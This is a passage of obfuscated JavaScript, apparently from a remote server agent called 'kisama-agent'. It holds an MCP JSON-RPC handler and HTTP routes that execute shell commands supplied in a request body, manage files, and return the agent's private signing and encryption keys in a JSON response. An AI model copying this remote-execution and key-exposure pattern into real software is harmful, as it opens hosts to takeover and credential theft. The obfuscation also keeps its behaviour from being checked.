                    'queryArgs': [oq(0x215)],
                    'destructive': !![]
                })
            ], A = Object['fromEntries'](z[oq(0xd29)](O => [
                O[oq(0xb27)],
                O
            ])), B = [
                {
                    'uri': oq(0x510),
                    'name': b[oq(0x13c)],
                    'description': b['FVKRW'],
                    'mimeType': b[oq(0x7a6)],
                    '_tool': oq(0x403)
                },
                {
                    'uri': b[oq(0x1fd)],
                    'name': b[oq(0x95f)],
                    'description': b[oq(0x144)],
                    'mimeType': b[oq(0x7a6)],
                    '_tool': b['CVuvZ']
                },
                {
                    'uri': b['FiPtt'],
                    'name': b['EkTXd'],
                    'description': oq(0xec6),
                    'mimeType': b[oq(0x7a6)],
                    '_tool': b['EmWMX']
                },
                {
                    'uri': b[oq(0x8a0)],
                    'name': b['tPltv'],
                    'description': b[oq(0x8db)],
                    'mimeType': b[oq(0x7a6)],
                    '_tool': b[oq(0xa24)]
                },
                {
                    'uri': oq(0x3bc),
                    'name': b[oq(0xd79)],
                    'description': oq(0x768),
                    'mimeType': 'application/json',
                    '_tool': oq(0xf99)
                },
                {
                    'uri': b['XzuHM'],
                    'name': oq(0xc90),
                    'description': b[oq(0x239)],
                    'mimeType': b['GgXmu'],
                    '_tool': oq(0x284)
                }
            ], C = Object[oq(0xe80)](B[oq(0xd29)](O => [
                O[oq(0x490)],
                O
            ]));
        function i(O, P) {
            const ov = oq;
            if (!P || b[ov(0x4fd)](typeof P, b[ov(0x3ed)]) || Array[ov(0xb1a)](P))
                throw new r(b[ov(0xaaf)]);
            const Q = O['inputSchema'][ov(0x10f3)] || {};
            for (const R of O[ov(0xc0e)]['required'] || []) {
                if (b['LWRRo'](P[R], undefined) || P[R] === null)
                    throw new r(ov(0xe92)['concat'](R));
            }
            for (const [S, T] of Object[ov(0x82e)](P)) {
                if (!Q[S] || b[ov(0xdd8)](T, undefined) || b[ov(0xe4b)](T, null))
                    continue;
                const U = Q[S], V = U[ov(0x143)];
                let W = !![];
                if (V === b[ov(0x20c)])
                    W = b[ov(0xb49)](typeof T, b[ov(0x20c)]);
                else {
                    if (b[ov(0xd9d)](V, 'boolean'))
                        W = typeof T === ov(0x371);
                    else {
                        if (V === b[ov(0x48c)])
                            W = typeof T === b[ov(0x46c)] && Number[ov(0xed)](T);
                        else {
                            if (b['TEvOa'](V, b[ov(0x46c)]))
                                W = b[ov(0x968)](typeof T, ov(0xf58));
                            else {
                                if (V === 'array')
                                    W = Array[ov(0xb1a)](T);
                                else {
                                    if (b['yEiSB'](V, b['eZdal']))
                                        W = b[ov(0x381)](typeof T, ov(0x443)) && !Array['isArray'](T);
                                }
                            }
                        }
                    }
                }
                if (!W)
                    throw new r(ov(0x4cb)[ov(0x10da)](S));
                if (Array[ov(0xb1a)](U[ov(0xefb)]) && !U[ov(0xefb)]['includes'](T))
                    throw new r('Invalid\x20value\x20for\x20argument:\x20'[ov(0x10da)](S));
            }
        }
        function h(O, P, Q, R) {
            const ow = oq, S = {
                    'QfGcu': b[ow(0xec7)],
                    'nPjyi': function (T, U) {
                        const ox = ow;
                        return b[ox(0x968)](T, U);
                    },
                    'LCPCt': function (T, U) {
                        const oy = ow;
                        return b[oy(0xf68)](T, U);
                    },
                    'qyRnn': function (T, U) {
                        const oz = ow;
                        return b[oz(0xf68)](T, U);
                    },
                    'LIDtj': function (T, U) {
                        return T >= U;
                    },
                    'alPIe': function (T, U) {
                        const oA = ow;
                        return b[oA(0xcfa)](T, U);
                    },
                    'MFgcG': b[ow(0x3b4)],
                    'NoBrd': b[ow(0x1e1)],
                    'CzwuC': function (T, U) {
                        const oB = ow;
                        return b[oB(0xf35)](T, U);
                    },
                    'bQiXp': b[ow(0x339)],
                    'iZtyM': function (T, U) {
                        return b['mPFHb'](T, U);
                    },
                    'fCexG': ow(0x2d7),
                    'sRHSS': b[ow(0x1e6)],
                    'faFbx': function (T, U) {
                        return b['QBkLO'](T, U);
                    },
                    'GUZoX': b[ow(0xc40)],
                    'LSHTx': b[ow(0x524)],
                    'Hftwe': b[ow(0x7ac)],
                    'nyxoL': b[ow(0x6ad)],
                    'CvgUC': function (T, U) {
                        const oC = ow;
                        return b[oC(0x82a)](T, U);
                    },
                    'OrZVs': b[ow(0x7a6)],
                    'SdhCY': b[ow(0x92f)],
                    'WVxTI': b[ow(0xed0)],
                    'tDhGk': function (T, U) {
                        const oD = ow;
                        return b[oD(0x4d2)](T, U);
                    },
                    'wwDyQ': b[ow(0x504)],
                    'EbkrH': b[ow(0xc7)],
                    'XApeE': function (T, U, V, W, X, Y) {
                        const oE = ow;
                        return b[oE(0x224)](T, U, V, W, X, Y);
                    },
                    'RLMxW': b[ow(0x76f)],
                    'mSmar': b[ow(0x11a8)],
                    'xOEgQ': b['cvbum'],
                    'SClCI': 'base64',
                    'XxRFX': function (T, U) {
                        const oF = ow;
                        return b[oF(0x842)](T, U);
                    }
                };
            return new Promise((T, U) => {
                const oG = ow, V = {
                        'wBYXV': S[oG(0x6e3)],
                        'hyyzw': function (a5, a6) {
                            return S['nPjyi'](a5, a6);
                        },
                        'VGBvd': function (a5, a6) {
                            const oH = oG;
                            return S[oH(0x1cc)](a5, a6);
                        },
                        'UEajK': oG(0xc23),
                        'HRKCp': function (a5, a6) {
                            const oI = oG;
                            return S[oI(0xe4c)](a5, a6);
                        },
                        'RvylT': function (a5, a6) {
                            const oJ = oG;
                            return S[oJ(0x41d)](a5, a6);
                        },
                        'MLCJi': function (a5, a6) {
                            const oK = oG;
                            return S[oK(0x417)](a5, a6);
                        },
                        'nBkbw': S[oG(0xc55)],
                        'krDTy': S[oG(0x1b9)]
                    }, W = a0z;
                if (!W || S[oG(0x879)](typeof W[oG(0x2a2)], S['bQiXp']) || !W[oG(0x2a2)]())
                    return S[oG(0xda1)](U, new Error('MCP\x20internal\x20loopback\x20unavailable'));
                const X = W['address']();
                let Y = S['fCexG'];
                if (X && X[oG(0x2a2)] && S[oG(0x879)](X['address'], S[oG(0x23d)]) && S[oG(0x11b)](X[oG(0x2a2)], '::') && S[oG(0x11b)](X[oG(0x2a2)], S[oG(0xe1d)]))
                    Y = X[oG(0x2a2)];
                if (X && S[oG(0x1156)](X[oG(0xb1f)], 'IPv6') && X[oG(0x2a2)] === '::')
                    Y = S[oG(0x9f8)];
                const Z = X[oG(0xcec)], a0 = S[oG(0x1156)](O, S[oG(0xe5)]) && (S[oG(0x1156)](P, S[oG(0x214)]) || P === S[oG(0x791)]);
                let a1 = '';
                if (R !== undefined && R !== null)
                    a1 = JSON['stringify'](R);
                const a2 = {};
                S['CvgUC'](a1, '') && (a2[oG(0x154)] = S[oG(0x635)], a2[S['SdhCY']] = Buffer[oG(0xcc5)](a1, S[oG(0x6e3)]));
                if (!a0) {
                    const a5 = k[oG(0x109c)]();
                    if (!a5)
                        return S['iZtyM'](U, new Error(S[oG(0xe91)]));
                    const a6 = Math[oG(0xf06)](S['tDhGk'](Date['now'](), 0x3e8))['toString'](), a7 = a0k[oG(0x28f)](0x10)[oG(0x1165)]('hex'), a8 = Buffer[oG(0x877)](a1, oG(0xe27)), a9 = a8[oG(0x77b)] > 0x0 ? a0k[oG(0xf3)](S['wwDyQ'])[oG(0xb10)](a8)[oG(0xf11)](S[oG(0x827)]) : '', aa = S[oG(0x4f0)](a0aQ, O, P, a9, a7, a6), ab = a0k[oG(0x1b2)](S['RLMxW']);
                    ab[oG(0xb10)](aa), a2[S[oG(0x7c9)]] = a7, a2[S[oG(0x912)]] = a6, a2[oG(0x39a)] = ab[oG(0x42c)](a5['ecdsa_private_key'])[oG(0x1165)](S[oG(0xc10)]);
                }
                let a3 = P;
                Q && Object['keys'](Q)[oG(0x77b)] && (a3 += S[oG(0x5ee)]('?', new URLSearchParams(Q)[oG(0x1165)]()));
                const a4 = a0g['request']({
                    'host': Y,
                    'port': Z,
                    'method': O,
                    'path': a3,
                    'headers': a2
                }, ac => {
                    const oL = oG, ad = [];
                    ac['on'](oL(0xb72), ae => ad[oL(0x685)](ae)), ac['on'](V[oL(0x1f7)], () => {
                        const oM = oL;
                        try {
                            let ae = Buffer[oM(0x10da)](ad), af = ae['toString'](V['wBYXV']);
                            const ag = V[oM(0xca)](V[oM(0xfa)](String, ac[oM(0x8d)][oM(0x1d6)] || '')['toLowerCase'](), oM(0x4de));
                            ag && (af = j['decryptData'](af, Buffer['from'](a0aH['SESSION_KEY'], V['UEajK'])), ae = Buffer[oM(0x877)](af, V[oM(0xf90)]));
                            const ah = V[oM(0xf40)](String, ac['headers'][oM(0x769)] || '');
                            let ai;
                            if (ah[oM(0xc15)]('application/json'))
                                try {
                                    ai = af ? JSON['parse'](af) : {};
                                } catch (aj) {
                                    ai = { 'raw': af };
                                }
                            else
                                ai = {
                                    'status': V[oM(0xd17)](ac['statusCode'], 0xc8) && V[oM(0x971)](ac[oM(0x52a)], 0x12c) ? 'ok' : V[oM(0x755)],
                                    'http_status': ac[oM(0x52a)],
                                    'content_type': ah,
                                    'encoding': V[oM(0x110f)],
                                    'content': ae[oM(0x1165)](V[oM(0x110f)]),
                                    'size': ae['length']
                                };
                            V[oM(0xfa)](T, {
                                'statusCode': ac[oM(0x52a)],
                                'data': ai
                            });
                        } catch (ak) {
                            U(ak);
                        }
                    });
                });
                a4['on'](S[oG(0xc55)], U);
                if (S[oG(0x879)](a1, ''))
                    a4[oG(0x438)](a1);
                a4[oG(0x199)]();
            });
        }
        async function g(O, P) {
            const oN = oq, Q = A[O];
            if (!Q)
                throw new r('Unknown\x20tool:\x20'['concat'](O));
            b[oN(0x19e)](i, Q, P);
            const R = Q[oN(0xc0e)]['properties'] || {};
            let S = Q[oN(0x97b)];
            S = S['replace'](/\{(\w+)\}/g, (X, Y) => String(P[Y]));
            const T = {};
            for (const X of Q[oN(0x699)]) {
                if (b['lynzj'](P[X], undefined) && P[X] !== null)
                    T[X] = String(P[X]);
            }
            let U;
            if (b[oN(0xd9d)](Q[oN(0xf9b)], b['jnPbO'])) {
                U = {};
                for (const [Y, Z] of Object['entries'](P)) {
                    if (R[Y] && b[oN(0x966)](Z, undefined))
                        U[Y] = Z;
                }
            } else {
                if (Q[oN(0xf9b)] === b[oN(0x7a0)]) {
                    U = P[Q[oN(0x535)]];
                    const a0 = R[Q[oN(0x535)]][oN(0x143)];
                    if (a0 === oN(0x443) && (typeof U !== b['eZdal'] || Array[oN(0xb1a)](U) || U === null))
                        throw new r(oN(0x4cb)[oN(0x10da)](Q[oN(0x535)]));
                    if (b[oN(0x80b)](a0, b[oN(0x491)]) && !Array['isArray'](U))
                        throw new r('Invalid\x20type\x20for\x20argument:\x20'['concat'](Q[oN(0x535)]));
                }
            }
            const {
                statusCode: V,
                data: W
            } = await b[oN(0x568)](h, Q[oN(0x4a9)], S, T, U);
            return b['NMDTq'](O, b[oN(0x10c5)]) && W && typeof W === oN(0x443) && (delete W[oN(0x4bc)], delete W[oN(0x9fb)]), {
                'data': W,
                'isError': b['ZtiEG'](V, 0x190)
            };
        }
        function f(O, P = ![]) {
            const oO = oq;
            let Q = JSON['stringify'](O);
            if (b[oO(0x7fb)](Q, undefined))
                Q = 'null';
            let R = ![];
            b[oO(0x733)](Buffer[oO(0xcc5)](Q, b[oO(0xec7)]), q) && (Q = Buffer['from'](Q, oO(0xe27))['subarray'](0x0, q)['toString'](b[oO(0xec7)]) + b[oO(0x826)], R = !![]);
            const S = {
                'content': [{
                        'type': b[oO(0x9ad)],
                        'text': Q
                    }],
                'isError': !!P
            };
            return R ? (S['truncated'] = !![], S[oO(0x196)] = { 'truncated': !![] }) : S[oO(0x196)] = O, S;
        }
        function d() {
            return {
                'tools': { 'listChanged': ![] },
                'resources': {
                    'subscribe': ![],
                    'listChanged': ![]
                }
            };
        }
        function c() {
            return {
                'name': 'kisama-agent',
                'version': a0aH['AGENT_VERSION']
            };
        }
        const D = async (O, P) => {
            const oP = oq, Q = (a2, a3, a4, a5 = 0xc8) => P[oP(0xe84)](a5)[oP(0xcaa)]({
                    'jsonrpc': '2.0',
                    'id': a2 === undefined ? null : a2,
                    'error': {
                        'code': a3,
                        'message': a4
                    }
                }), R = (a2, a3, a4) => {
                    const oQ = oP;
                    if (a4)
                        a3 = Object[oQ(0xfea)]({}, a3, { 'resultType': a3['resultType'] || b[oQ(0x8b7)] });
                    return P[oQ(0xcaa)]({
                        'jsonrpc': '2.0',
                        'id': a2,
                        'result': a3
                    });
                };
            let S;
            if (Buffer[oP(0x4ae)](O[oP(0xcf6)]))
                S = O['body']['toString'](b[oP(0xec7)]);
            else {
                if (b[oP(0xb49)](typeof O[oP(0xcf6)], oP(0x810)))
                    S = O['body'];
                else {
                    if (O[oP(0xcf6)] && b[oP(0x968)](typeof O[oP(0xcf6)], b[oP(0x3ed)]))
                        S = JSON[oP(0xe5f)](O[oP(0xcf6)]);
                    else
                        S = '';
                }
            }
            if (S && b['tNBYl'](Buffer[oP(0xcc5)](S, oP(0xe27)), p))
                return b[oP(0x568)](Q, null, -0x7f58, b[oP(0x3f9)], 0x19d);
            if (b['tJFYo'](typeof O[oP(0xcf6)], b[oP(0x3ed)]) && b[oP(0x777)](O[oP(0xcf6)], null) && !Buffer[oP(0x4ae)](O[oP(0xcf6)]) && b[oP(0x381)](Object[oP(0xbfb)](O[oP(0xcf6)])[oP(0x77b)], 0x0))
                S = '';
            if (b[oP(0x7fb)](S, ''))
                return b[oP(0x65d)](Q, null, -0x7f58, b[oP(0x211)], 0x190);
            let T;
            try {
                T = JSON['parse'](S);
            } catch (a2) {
                return b['zyEfk'](Q, null, -0x7fbc, b[oP(0xc53)], 0x190);
            }
            if (Array[oP(0xb1a)](T))
                return b[oP(0x10bc)](Q, null, -0x7f58, b[oP(0x83)], 0x190);
            if (!T || b[oP(0x966)](typeof T, oP(0x443)))
                return b['jqJrb'](Q, null, -0x7f58, 'Invalid\x20Request', 0x190);
            const U = !Object[oP(0x607)][oP(0x5db)][oP(0x392)](T, 'id'), V = b['PUNWv'](T['id'], undefined) ? null : T['id'], W = T['method'];
            if (T[oP(0x3a5)] !== b[oP(0x10ab)] || typeof W !== 'string' || !W)
                return b[oP(0x416)](Q, V, -0x7f58, b['grYRy'], 0x190);
            if (U)
                return P[oP(0xe84)](0xca)['end']();
            const X = b[oP(0x237)](String, O[oP(0x8d)][b[oP(0xbee)]] || '');
            if (X && !n['includes'](X))
                return b[oP(0x853)](Q, V, -0x7d00, 'Unsupported\x20protocol\x20version:\x20'[oP(0x10da)](X), 0x190);
            let Y = b[oP(0x915)](X, o);
            const Z = O['headers']['mcp-method'];
            if (Z && b['cLUgF'](b[oP(0x237)](String, Z), W))
                return b[oP(0x65d)](Q, V, -0x7d14, b[oP(0x867)], 0x190);
            const a0 = T[oP(0xbe6)] === undefined || b[oP(0xb49)](T[oP(0xbe6)], null) ? {} : T[oP(0xbe6)];
            if (b[oP(0xab4)](typeof a0, b[oP(0x3ed)]) || Array['isArray'](a0))
                return b[oP(0xef8)](Q, V, -0x7f5a, 'Invalid\x20params');
            const a1 = O[oP(0x8d)][b[oP(0x7bf)]];
            if (a1) {
                const a3 = b['ddqxy'](W, b[oP(0xeda)]) ? a0[oP(0xb27)] : W === b[oP(0x10a9)] ? a0['uri'] : undefined;
                if (a3 !== undefined && b[oP(0x777)](b[oP(0x237)](String, a1), a3))
                    return b[oP(0x10bc)](Q, V, -0x7d14, b[oP(0x867)], 0x190);
            }
            try {
                if (W === b['KwIaO']) {
                    const a4 = a0['protocolVersion'] || n[b[oP(0xfdc)](n['length'], 0x1)], a5 = n[oP(0xc15)](a4) ? a4 : n[n[oP(0x77b)] - 0x1];
                    if (a4 === o)
                        Y = !![];
                    return R(V, {
                        'protocolVersion': a5,
                        'capabilities': d(),
                        'serverInfo': b[oP(0x1c2)](c)
                    }, Y);
                }
                if (b[oP(0x1064)](W, 'server/discover'))
                    return R(V, {
                        'protocolVersions': n['slice'](),
                        'capabilities': b['qmnDu'](d),
                        'serverInfo': c()
                    }, !![]);
                if (W === b[oP(0x7f5)])
                    return b[oP(0xf03)](R, V, {}, Y);
                if (W === b[oP(0x874)])
                    return b[oP(0xa12)](R, V, {
                        'tools': z[oP(0xd29)](a6 => {
                            const a7 = {};
                            for (const [a8, a9] of Object['entries'](a6))
                                if (!a8['startsWith']('_'))
                                    a7[a8] = a9;
                            return a7;
                        }),
                        'ttlMs': 0x0,
                        'cacheScope': b[oP(0x9d9)]
                    }, Y);
                if (W === b[oP(0xeda)]) {
                    if (typeof a0['name'] !== b['ZQYcd'] || !a0[oP(0xb27)])
                        throw new r(b[oP(0x180)]);
                    const a6 = b['uVKCH'](a0['arguments'], undefined) || b['CFEGd'](a0[oP(0xd49)], null) ? {} : a0['arguments'], {
                            data: a7,
                            isError: a8
                        } = await b[oP(0x19e)](g, a0[oP(0xb27)], a6);
                    return b['jkJzC'](R, V, b[oP(0x19e)](f, a7, a8), Y);
                }
                if (W === b[oP(0x4a8)])
                    return b['uJSca'](R, V, {
                        'resources': B['map'](a9 => {
                            const oR = oP, aa = {};
                            for (const [ab, ac] of Object['entries'](a9))
                                if (!ab[oR(0x1071)]('_'))
                                    aa[ab] = ac;
                            return aa;
                        }),
                        'ttlMs': 0x0,
                        'cacheScope': b[oP(0x9d9)]
                    }, Y);
                if (b[oP(0xd8b)](W, b[oP(0x10a9)])) {
                    const a9 = a0[oP(0x490)], aa = b[oP(0x7fb)](typeof a9, oP(0x810)) ? C[a9] : null;
                    if (!aa)
                        throw new r('Unknown\x20resource:\x20'[oP(0x10da)](a9));
                    const {
                        data: ab,
                        isError: ac
                    } = await b['WQTmg'](g, aa[oP(0x552)], {});
                    if (ac)
                        return b[oP(0x41e)](Q, V, -0x7f5b, oP(0xa5a));
                    return R(V, {
                        'contents': [{
                                'uri': a9,
                                'mimeType': b['GgXmu'],
                                'text': JSON[oP(0xe5f)](ab)
                            }]
                    }, Y);
                }
                return Q(V, -0x7f59, oP(0xa26)['concat'](W));
            } catch (ad) {
                if (b[oP(0x6ac)](ad, r))
                    return b[oP(0x812)](Q, V, -0x7f5a, ad['message']);
                return a0S[oP(0x384)]('[MCP]\x20工具调用异常:\x20'[oP(0x10da)](ad[oP(0x163)])), b[oP(0xa12)](Q, V, -0x7f5b, b[oP(0x94f)]);
            }
        };
        m['post'](b[oq(0x959)], D), m[oq(0xaa6)](oq(0xda5), D), a0S[oq(0x16d)](b[oq(0x9e)]), m[oq(0x951)](b['sQopO'], async (O, P) => {
            const oS = oq;
            try {
                const Q = await a0aH[oS(0x113f)](), R = await a0aH[oS(0x112e)](Q[oS(0x7f)] || ''), S = await a0aH[oS(0xaea)](), T = a0aS[oS(0x352)](Q, R, S);
                b[oS(0x7fb)](O[oS(0x9e7)], !![]) ? (T[oS(0x4bc)] = a0aH[oS(0xd86)], T[oS(0x9fb)] = a0aH[oS(0x545)]) : (T[oS(0x4bc)] = null, T[oS(0x9fb)] = null), P[oS(0xcaa)](T), b['NMDTq'](a0aH['KMODE'], '1') && a0cW[oS(0xf71)]();
            } catch (U) {
                P[oS(0xe84)](0x1f4)[oS(0xcaa)]({
                    'status': oS(0x384),
                    'message': U[oS(0x163)]
                });
            }
        }), m['get'](b[oq(0x76e)], (O, P) => {
            const oT = oq;
            let Q = a0aH[oT(0x287)];
            if (O['query']['ttl'] !== undefined) {
                const V = parseInt(O['query'][oT(0x5e3)], 0xa);
                if (Number[oT(0x39e)](V) || b['wogQd'](V, 0x1) || b[oT(0x733)](V, a0aH[oT(0xdaa)]))
                    return P['status'](0x1a6)[oT(0xcaa)]({ 'error': 'ttl\x20must\x20be\x20an\x20integer\x20between\x201\x20and\x20'['concat'](a0aH[oT(0xdaa)]) });
                Q = V;
            }
            const R = typeof O[oT(0xf80)][oT(0xf12)] === oT(0x810) ? O[oT(0xf80)][oT(0xf12)][oT(0xa4d)]()[oT(0x9f4)]() : '';
            let S;
            if (b[oT(0x1ca)](R, '') || b[oT(0xcca)](R, b[oT(0x63b)]))
                S = 'full';
            else {
                if (b[oT(0xb7a)](R, oT(0x1151)))
                    S = b[oT(0xcb8)];
                else
                    return P[oT(0xe84)](0x1a6)[oT(0xcaa)]({ 'error': b[oT(0x59c)] });
            }
            const T = k['getOrCreate'](Q), U = W => new Date(W * 0x3e8)[oT(0x82f)]()[oT(0xe3b)](oT(0x264), 'Z');
            P[oT(0xcaa)]({
                'status': 'ok',
                'key_id': T['key_id'],
                'ttl_seconds': T[oT(0x902)],
                'created_at': b[oT(0x237)](U, T['created_at']),
                'expires_at': b[oT(0xeee)](U, T[oT(0x1070)]),
                'mcp_token': T[oT(0x107c)],
                'mcp_expires_at': U(T[oT(0x1070)]),
                'ecdsa': b[oT(0xcca)](S, b[oT(0xcb8)]) ? {
                    'private_key': T[oT(0x480)],
                    'public_key': T['ecdsa_public_b64']
                } : {
                    'private_key': T[oT(0xe00)][oT(0xa4d)](),
                    'public_key': T['ecdsa_public_key'][oT(0xa4d)]()
                },
                'ecies': b['KtkaD'](S, b[oT(0xcb8)]) ? {
                    'private_key': T[oT(0xa48)],
                    'public_key': T[oT(0x2df)]
                } : {
                    'private_key': T[oT(0xa48)],
                    'public_key': T[oT(0xacd)]
                }
            });
        }), m['get'](b['CMVTk'], async (O, P) => {
            const oU = oq, Q = {
                    'nWtcm': function (R, S) {
                        return R / S;
                    },
                    'RoEtQ': b['oURDj']
                };
            try {
                const R = Math['floor'](b['LXpPk'](Date['now'](), 0x3e8));
                !a0aH[oU(0x90b)] || R - a0aH[oU(0x112d)] > a0aH['STATUS_CACHE_TTL'] ? (!a0aH[oU(0xd6c)] && (a0aH[oU(0xd6c)] = l['getRealtimeInfo']()[oU(0x4ca)](T => {
                    const oV = oU, U = oV(0x3ef)[oV(0x136)]('|');
                    let V = 0x0;
                    while (!![]) {
                        switch (U[V++]) {
                        case '0':
                            a0aH[oV(0x112d)] = Math[oV(0xf06)](Q['nWtcm'](Date[oV(0x50d)](), 0x3e8));
                            continue;
                        case '1':
                            a0aH[oV(0xd6c)] = null;
                            continue;
                        case '2':
                            a0S['debug'](Q[oV(0x96b)]);
                            continue;
                        case '3':
                            a0aH[oV(0x90b)] = T;
                            continue;
                        case '4':
                            return T;
                        }
                        break;
                    }
                })[oU(0x3e6)](T => {
                    a0aH['_status_fetch_promise'] = null;
                    throw T;
                })), await a0aH['_status_fetch_promise']) : a0S[oU(0x16d)](b[oU(0xb0b)]);
                const S = { ...a0aH['_status_cache'] };
                P[oU(0xcaa)](S);
            } catch (T) {
                P[oU(0xe84)](0x1f4)['json']({
                    'status': b[oU(0x3b4)],
                    'message': T['message']
                });
            }
        });
        const E = async (O, P) => {
            const oW = oq;
            try {
                let Q = null;
                if (b[oW(0x61e)](typeof O[oW(0xcf6)], b[oW(0x20c)]))
                    Q = O[oW(0xcf6)]['trim']();
                else
                    O[oW(0xcf6)] && b[oW(0x130)](typeof O['body'], oW(0x443)) && (Q = O[oW(0xcf6)][oW(0xb60)] || '');
                if (!Q)
                    return P[oW(0xe84)](0x190)['json']({
                        'status': b[oW(0x3b4)],
                        'message': oW(0xe2b)
                    });
                const R = await a0aT['execute'](Q, {
                    'cwd': O['body']['cwd'],
                    'env': O[oW(0xcf6)][oW(0xa18)],
                    'timeout': a0aH[oW(0x35f)]
                });
                P['json'](R);
            } catch (S) {
                P[oW(0xe84)](0x1f4)[oW(0xcaa)]({
                    'status': oW(0x384),
                    'message': S[oW(0x163)]
                });
            }
        };
        m['post'](b['qndWz'], E);
        for (const O of [
                b[oq(0xffe)],
                oq(0x1058),
                b[oq(0x8cd)]
            ]) {
            m[oq(0xaa6)](O, E);
        }
        m[oq(0xaa6)](b['ZLNFI'], async (P, Q) => {
            const oX = oq;
            try {
                const R = await a0aY[oX(0x991)](P['body'][oX(0xd60)], P[oX(0xcf6)][oX(0x4e2)]);
                Q['json']({
                    'status': 'ok',
                    'count': R['length'],
                    'files': R
                });
            } catch (S) {
                Q[oX(0xe84)](0x1f4)['json']({
                    'status': 'error',
                    'message': S[oX(0x163)]
                });
            }
        }), m[oq(0xaa6)](b[oq(0xf64)], async (P, Q) => {
            const oY = oq;
            try {
                const R = await a0aY[oY(0xd41)](P[oY(0xcf6)][oY(0xab1)] || []);
                Q[oY(0xcaa)]({
                    'status': 'ok',
                    'files': R
                });
            } catch (S) {
                Q[oY(0xe84)](0x1f4)['json']({
                    'status': b[oY(0x3b4)],
                    'message': S[oY(0x163)]
                });
            }
        }), m[oq(0x653)](b[oq(0xf64)], async (P, Q) => {
            const oZ = oq;
            try {
                const R = P['body'][oZ(0x1053)] || {}, S = b[oZ(0xfed)](P[oZ(0xcf6)][oZ(0x4e2)], !![]), T = await a0aY[oZ(0x658)](R, S);
                Q[oZ(0xcaa)](T);
            } catch (U) {
                Q['status'](0x1f4)[oZ(0xcaa)]({
                    'status': b[oZ(0x3b4)],
                    'message': U[oZ(0x163)]
                });
            }
        }), m['post'](oq(0x32b), async (P, Q) => {
            const p0 = oq;
            try {
                const R = await a0aY[p0(0xb8c)](P[p0(0xcf6)]['path']);
                Q[p0(0xcaa)](R);
            } catch (S) {
                Q[p0(0xe84)](0x1f4)[p0(0xcaa)]({
                    'status': b[p0(0x3b4)],
                    'message': S[p0(0x163)]
                });
            }
        }), m[oq(0xaa6)](b[oq(0x747)], async (P, Q) => {
            const p1 = oq;
            try {
                const R = await a0aY['uploadFile'](P[p1(0xcf6)][p1(0xd60)], P[p1(0xcf6)]['filename'], P[p1(0xcf6)]['content'], P[p1(0xcf6)][p1(0x5be)], P['body'][p1(0xbb3)]);
                Q[p1(0xcaa)](R);
            } catch (S) {
                Q['status'](0x1f4)[p1(0xcaa)]({
                    'status': b['MsdTu'],
                    'message': S[p1(0x163)],
                    'reason': b[p1(0xeee)](a0aW, S)
                });
            }
        }), m[oq(0xaa6)](oq(0xa0f), a0f[oq(0xe78)]({
            'type': b['DxcJF'],
            'limit': oq(0x4bb)
        }), async (P, Q) => {
            const p2 = oq;
            try {
                const R = b[p2(0xf68)](decodeURIComponent, P[p2(0x8d)][p2(0x116a)] || ''), S = decodeURIComponent(P[p2(0x8d)][p2(0x492)] || ''), T = P[p2(0x8d)][b[p2(0x10b3)]], U = P[p2(0x8d)][p2(0x2db)];
                if (!R || !S)
                    return Q[p2(0xe84)](0x190)[p2(0xcaa)]({
                        'status': 'error',
                        'completed': ![],
                        'message': p2(0x2bb),
                        'reason': b[p2(0x616)]
                    });
                const V = b[p2(0xaf5)](T, undefined) ? b[p2(0x731)](parseInt, String(T), 0xa) : null, W = b[p2(0xaf5)](U, undefined) ? b[p2(0x19e)](parseInt, b['TKUMi'](String, U), 0xa) : null, X = P[p2(0xcf6)];
                if (!Buffer[p2(0x4ae)](X))
                    return Q[p2(0xe84)](0x190)[p2(0xcaa)]({
                        'status': b['MsdTu'],
                        'completed': ![],
                        'message': b['yOUKw'],
                        'reason': b[p2(0x616)]
                    });
                const Y = await a0aY[p2(0x3e0)](R, S, X, V, W);
                Q[p2(0xcaa)](Y);
            } catch (Z) {
                Q['status'](0x1f4)['json']({
                    'status': b[p2(0x3b4)],
                    'completed': ![],
                    'message': Z[p2(0x163)],
                    'reason': b[p2(0x237)](a0aW, Z)
                });
            }
        }), m[oq(0xaa6)](b[oq(0x800)], async (P, Q) => {
            const p3 = oq;
            try {
                const R = await a0aY['downloadFile'](P[p3(0xcf6)]['path']);
                Q[p3(0xaca)](p3(0x1f1), R[p3(0x435)][p3(0x1165)]()), Q[p3(0xaca)](b[p3(0x228)], R['path']), Q['set'](b[p3(0xe1c)], b[p3(0x152)]);
                if (!a0aH[p3(0xe12)] && b['LWRRo'](P['header'](p3(0x936)), '1') && b[p3(0x733)](a0aH[p3(0xbea)], 0x0) && R[p3(0x435)] <= a0aH[p3(0xbea)])
                    try {
                        const S = j[p3(0xdb9)](R['content'], Buffer[p3(0x877)](a0aH[p3(0xd86)], b[p3(0xaae)]));
                        return Q['set'](p3(0x1d6), 'true'), Q[p3(0x6a5)](S);
                    } catch (T) {
                        return Q[p3(0xe84)](0x1f4)[p3(0xcaa)]({
                            'status': b[p3(0x3b4)],
                            'message': b['SLdgH']
                        });
                    }
                return Q[p3(0x6a5)](R[p3(0x286)]);
            } catch (U) {
                Q[p3(0xe84)](0x1f4)['json']({
                    'status': p3(0x384),
                    'message': U['message']
                });
            }
        }), m[oq(0x7b1)](b[oq(0x747)], async (P, Q) => {
            const p4 = oq;
            try {
                let R = P[p4(0xcf6)]['paths'];
                if (!R || !Array[p4(0xb1a)](R)) {
                    R = [];
                    if (P[p4(0xcf6)][p4(0xd60)])
                        R[p4(0x685)](P[p4(0xcf6)][p4(0xd60)]);
                    if (P['body'][p4(0xb3e)])
                        R[p4(0x685)](P[p4(0xcf6)][p4(0xb3e)]);
                }
                const S = await a0aY[p4(0x115b)](R);
                Q['json']({
                    'status': 'ok',
                    'results': S
                });
            } catch (T) {
                Q[p4(0xe84)](0x1f4)[p4(0xcaa)]({
                    'status': b[p4(0x3b4)],
                    'message': T[p4(0x163)]
                });
            }
        }), m['put']('/api/file', async (P, Q) => {
            const p5 = oq;
            try {
                const R = P['body'] || {}, S = await a0aY[p5(0x698)](R['move_map'] || R);
                Q[p5(0xcaa)](a0aY[p5(0x283)](S));
            } catch (T) {
                Q[p5(0xe84)](0x1f4)[p5(0xcaa)]({
                    'status': b[p5(0x3b4)],
                    'message': T[p5(0x163)],
                    'reason': b[p5(0x237)](a0aW, T)
                });
            }
        }), m[oq(0xaa6)](b[oq(0x5cc)], async (P, Q) => {
            const p6 = oq;
            try {
                const R = await a0aY[p6(0x34e)](P[p6(0xcf6)] || {});
                Q[p6(0xcaa)](a0aY[p6(0x283)](R));
            } catch (S) {
                Q[p6(0xe84)](0x1f4)[p6(0xcaa)]({
                    'status': b[p6(0x3b4)],
                    'message': S[p6(0x163)],
